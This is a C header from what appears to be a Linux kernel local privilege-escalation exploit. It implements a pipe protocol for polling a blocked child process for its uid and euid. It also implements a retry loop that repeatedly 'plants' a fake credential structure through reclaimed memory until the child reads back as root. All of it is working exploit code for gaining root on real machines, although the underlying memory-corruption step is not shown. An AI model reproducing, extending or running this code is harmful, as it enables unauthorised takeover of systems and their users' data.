/*
 * Child credential probe and fake-cred repair loop.  Kept in a header so the
 * host C test can drive the pipe protocol without building the exploit.
 */
#ifndef TIMER_PROBE_H
#define TIMER_PROBE_H

#include <errno.h>
#include <poll.h>
#include <stddef.h>
#include <unistd.h>

#define CHILD_PROBE 0x50524f42
#define CHILD_PROBE_TIMEOUT_MS 30000

struct child_probe
{
    int magic;
    int uid, euid;
};

enum probe_plant_result
{
    PROBE_PLANT_OK,
    PROBE_PLANT_RETRY,
    PROBE_PLANT_FAIL
};

typedef enum probe_plant_result (*probe_plant_fn)(unsigned long long target,
                                                  const char *what, int attempt,
                                                  unsigned char *raw);

static long now_ms(void);
static void logf(const char *fmt, ...);

/*
 * Ask the blocked child for its current uid/euid.  It answers on fd 4; this
 * only works while the child is still waiting on fd 3 for its wake byte.
 */
static int probe_child(int go_fd, int st_fd, int *uid, int *euid)
{
    struct child_probe q;
    struct pollfd pf = {.fd = st_fd, .events = POLLIN};
    size_t got = 0;
    long end = now_ms() + CHILD_PROBE_TIMEOUT_MS;
    char c = 'Q';
    ssize_t w;

    do
        w = write(go_fd, &c, 1);
    while (w < 0 && (errno == EINTR || errno == EAGAIN));
    if (w != 1)
        return -1;
    while (got < sizeof(q) && now_ms() < end)
    {
        int pr = poll(&pf, 1, 200);
        ssize_t r;

        if (pr < 0)
        {
            if (errno == EINTR)
                continue;
            return -1;
        }
        if (!pr)
            continue;
        r = read(st_fd, (char *)&q + got, sizeof(q) - got);
        if (r < 0 && errno == EINTR)
            continue;
        if (r <= 0)
            return -1;
        got += (size_t)r;
    }
    if (got != sizeof(q) || q.magic != CHILD_PROBE)
        return -1;
    *uid = q.uid;
    *euid = q.euid;
    return 0;
}

/*
 * A plant that reports OK only proves its page was reclaimed; the reap can
 * still skip the stale node, leaving the fake cred field unchanged (seen as
 * uid=-118 or euid=-119 on a fresh boot).  Probe the blocked child after each
 * planted write and redo the plant until the field reads back, counting both
 * retryable plant failures and silent misses against one 4-plant budget.
 */
static int fix_fake_field(int go_fd, int st_fd, unsigned long long target,
                          int field, const char *what, unsigned char *raw,
                          probe_plant_fn plant)
{
    for (int attempt = 1; attempt <= 4; attempt++)
    {
        enum probe_plant_result pr = plant(target, what, attempt, raw);
        int uid = -1, euid = -1;

        if (pr == PROBE_PLANT_FAIL)
            return -1;
        if (pr == PROBE_PLANT_RETRY)
            continue;
        if (probe_child(go_fd, st_fd, &uid, &euid))
        {
            logf("[!] %s probe failed\n", what);
            return -1;
        }
        if (field == 0 ? uid == 0 : euid == 0)
            return 0;
        logf("[!] %s plant missed (uid=%d euid=%d, attempt=%d)\n", what, uid,
             euid, attempt);
    }
    logf("[-] %s missed after 4 plants\n", what);
    return -1;
}

#endif /* TIMER_PROBE_H */
